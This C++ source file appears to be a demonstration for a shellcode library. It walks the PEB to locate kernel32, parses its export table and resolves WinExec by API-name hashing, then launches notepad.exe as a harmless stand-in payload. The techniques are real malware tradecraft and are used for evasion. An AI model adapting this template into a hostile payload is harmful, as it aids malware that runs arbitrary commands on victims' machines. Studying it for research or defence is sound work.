import lbyte.stx ; // Types --------
import winstructs; // PE structs ---
import utils     ; // Helpers ------

using namespace lbyte::stx          ;
using namespace lbyte::stx::seq     ;
using namespace lbyte::stx::literals;

// idk
#include "macros.hpp"

extern "C" [[gnu::section(".payload"), gnu::used]]
func payload() -> void
{
    using WinExecSig = u32(const u8*, u32);

    // -- PEB --------------------------------------------------------------------------------------
    // Use notepad.exe instead of calc.exe for compatibility with the default Wine environment.
    let cmd   = "notepad.exe\0"_vstr;
    let peb   = get_peb<win::PEB>();

    // -- Resolve Kernel32 through InMemoryOrderModuleLis ------------------------------------------
    let ker32 = module_entry<2>( peb )->DllBase;

    // -- Parse PE headers and locate the export directory -----------------------------------------
    let dos   = ker32[0].as_p<win::DOS_HEADER>();

    let nt    = ker32[dos->e_lfanew                                     ].as_p<win::NT_HEADERS64    >();
    let exp   = ker32[nt->OptionalHeader.DataDirectory[0].VirtualAddress].as_p<win::EXPORT_DIRECTORY>();

    let funcs = ker32[exp->AddressOfFunctions   ].as_p<u32>();
    let names = ker32[exp->AddressOfNames       ].as_p<u32>();
    let ords  = ker32[exp->AddressOfNameOrdinals].as_p<u16>();

    // -- Walk the export table using API hashing --------------------------------------------------
    for ( let &&idx : range(exp->NumberOfNames) ) {
        let rva  = funcs[ords [idx].read<u16  >()].read<rva_s>();
        let name = ker32[names[idx].read<rva_s>()].as_p<u8   >();

        if ( FnvHash::cstr(name.raw()) == FnvHash::str<"WinExec"> ) {
            null << ker32[rva].call<WinExecSig>(cmd.data(), 5);
            break;
        }
    }
}
